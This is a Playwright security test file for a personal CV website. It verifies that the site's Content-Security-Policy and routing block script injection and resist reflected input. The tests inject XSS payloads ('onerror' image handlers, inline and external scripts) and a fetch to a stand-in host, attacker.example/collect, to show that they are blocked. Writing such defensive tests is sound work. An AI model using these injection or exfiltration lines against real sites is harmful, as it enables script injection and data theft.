import { expect, test } from "../support/fixtures.js";

test.describe("Content-Security-Policy", () => {
  test.use({
    allowedProblems: [
      "Content Security Policy", // Chromium, WebKit
      "Content-Security-Policy", // Firefox
      "missing-on-purpose",
      "404 (Not Found)",
      "attacker.example",
    ],
  });

  test("blocks injected inline and external scripts, eval and outside requests", async ({ page }) => {
    // Answer the outside host locally so that only the CSP can block it.
    await page.route("https://attacker.example/**", (route) =>
      route.fulfill({
        contentType: "text/javascript",
        headers: { "Access-Control-Allow-Origin": "*" },
        body: "window.externalRan = true;",
      }),
    );
    await page.goto("/");
    await expect(page.getByText("IBRAHIM,")).toBeVisible();

    const result = await page.evaluate(async () => {
      const inline = document.createElement("script");
      inline.textContent = "window.inlineRan = true;";
      document.body.append(inline);

      const holder = document.createElement("div");
      holder.innerHTML = '<img src="/missing-on-purpose" onerror="window.handlerRan = true">';
      const failed = new Promise((resolve) => {
        holder.firstChild.addEventListener("error", resolve);
      });
      document.body.append(holder);
      await failed;

      const external = document.createElement("script");
      external.src = "https://attacker.example/x.js";
      const settled = new Promise((resolve) => {
        external.onload = resolve;
        external.onerror = resolve;
      });
      document.body.append(external);
      await settled;

      const leaked = await fetch("https://attacker.example/collect").then(
        () => true,
        () => false,
      );
      let evaluated = true;
      try {
        window.eval("1");
      } catch {
        evaluated = false;
      }
      return {
        evaluated,
        inline: Boolean(window.inlineRan),
        handler: Boolean(window.handlerRan),
        external: Boolean(window.externalRan),
        leaked,
      };
    });

    expect(result).toEqual({
      evaluated: false,
      inline: false,
      handler: false,
      external: false,
      leaked: false,
    });
  });
});

test.describe("unknown address", () => {
  test.use({ allowedProblems: ["/no-such-page", "404 (Not Found)"] });

  test("answers 404 and still shows the site", async ({ page }) => {
    const response = await page.goto("/no-such-page");
    expect(response.status()).toBe(404);
    await expect(page.getByText("IBRAHIM,")).toBeVisible();
  });
});

test("unknown hash routes fall back to the home page without reflecting input", async ({ page }) => {
  await page.goto("/#/<img src=x onerror=window.injected=1>");
  await expect(page.getByText("IBRAHIM,")).toBeVisible();
  expect(await page.evaluate(() => window.injected)).toBeUndefined();
});

test.describe("CV unavailable", () => {
  test.use({ allowedProblems: ["CV.pdf", "CV preview failed", "500 (Internal Server Error)"] });

  test("shows a generic message without technical details", async ({ page }) => {
    await page.route("**/assets/CV.pdf*", (route) =>
      route.fulfill({ status: 500, body: "internal detail" }),
    );
    await page.goto("/#/cv");
    const alert = page.getByRole("alert");
    await expect(alert).toContainText("Could not load the CV preview.");
    await expect(alert).not.toContainText(/http|500|response|internal detail/i);
    await expect(page.getByRole("link", { name: "Open PDF" })).toBeVisible();
  });
});
